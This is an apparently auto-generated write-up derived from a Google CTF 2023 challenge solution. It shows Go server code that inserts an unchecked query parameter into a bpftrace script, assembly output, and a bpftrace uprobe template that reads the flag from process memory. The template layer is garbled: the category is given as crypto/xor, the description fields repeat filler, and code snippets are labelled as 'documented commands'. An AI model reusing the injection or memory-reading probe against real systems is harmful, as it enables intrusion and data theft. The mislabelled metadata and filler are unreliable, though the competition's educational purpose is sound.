# Totally Not Brute Force Writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-1AE346565BF380A6`
> Repository: google/google-ctf
> Original path: 2023/quals/misc-totallynotbruteforce/solution/README.md
> Source: https://github.com/google/google-ctf/blob/3aae686bc6fc976304c7d50b9c3b6b6ada3613a7/2023/quals/misc-totallynotbruteforce/solution/README.md
> License: Apache-2.0
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `xor`
**Platform:** 2023
**Difficulty:** 

## Description

Public 2023 write-up for Totally Not Brute Force Writeup.

## Concept

Public 2023 write-up for Totally Not Brute Force Writeup.

## Objective

Reproduce the documented solution for Totally Not Brute Force Writeup and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```go
params := r.URL.Query()
f, ok := params["flag"]
if !ok || len(f) < 1 {
    w.WriteHeader(http.StatusOK)
    fmt.Fprint(w, index)
    return
}

result := true
for _, client := range clients {
    req := &proto.<REDACTED_FLAG>
    res, err := client.CheckFlag(r.Context(), req)
    if err != nil {
        log.Println("error while checking flag:", err, "request:", req)
        w.WriteHeader(http.StatusInternalServerError)
        return
    }

    result = result && res.GetOk()
}

if result {
    w.WriteHeader(http.StatusOK)
    fmt.Fprintln(w, "ok")
    return
}

w.WriteHeader(http.StatusForbidden)
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```go
params := r.URL.Query()

timeout := "5"
if ts, ok := params["t"]; ok && len(ts) > 0 {
    timeout = ts[0]
}

if !pattern.Match([]byte(timeout)) {
    log.Println(timeout, "did not match the pattern")
    w.WriteHeader(http.StatusInternalServerError)
    return
}

f, err := os.CreateTemp("", "probe*.bt")
if err != nil {
    log.Println("can't write a temporary file", err)
    w.WriteHeader(http.StatusInternalServerError)
    return
}
defer os.Remove(f.Name())

s := "interval:s:" + timeout + " { exit() } profile:hz:99 /pid == $1/ { @[ustack] = count() }\n"
f.WriteString(s)
f.Close()
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

**Expected:** main.go:90      0x88b6bf        0fb64c243f              movzx ecx, byte ptr 
[rsp+0x3f]
main.go:90      0x88b6c4        84c9                    test cl, cl
main.go:90      0x88b6c6        740f                    jz 0x88b6d7
flag.pb.go:111  0x88b6c8        4885c0                  test rax, rax
flag.pb.go:111  0x88b6cb        7406                    jz 0x88b6d3
flag.pb.go:112  0x88b6cd        0fb64828                movzx ecx, byte ptr [rax+0x28]
main.go:90      0x88b6d1        eb06                    jmp 0x88b6d9
main.go:90      0x88b6d3        31c9                    xor ecx, ecx
main.go:90      0x88b6d5        eb02                    jmp 0x88b6d9

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

Documented artifact:
2137 /1==0/ {}
uprobe:{{ .ExePath }}:runtime.execute {
  @gids[tid] = reg("ax");
}
uprobe:{{ .ExePath }}:main.main.func2 {
  $gid = @gids[tid];
  delete(@hit[$gid]);
}
uprobe:{{ .ExePath }}:main.main.func2+657 /reg("cx") != 0/ {
  $gid = @gids[tid];
  @hit[$gid]++;
  if (@hit[$gid] != {{ .Iter }}) { return; }

  $sp = reg("sp");
  $ptr = $sp + 96;
  printf("XXXX %r XXXX\n", buf(**$ptr, *(*$ptr+8)));
  exit();
}
//

## Source

- Repository: `google/google-ctf`
- Path: `2023/quals/misc-totallynotbruteforce/solution/README.md`
- Commit: `3aae686bc6fc976304c7d50b9c3b6b6ada3613a7`
- URL: https://github.com/google/google-ctf/blob/3aae686bc6fc976304c7d50b9c3b6b6ada3613a7/2023/quals/misc-totallynotbruteforce/solution/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
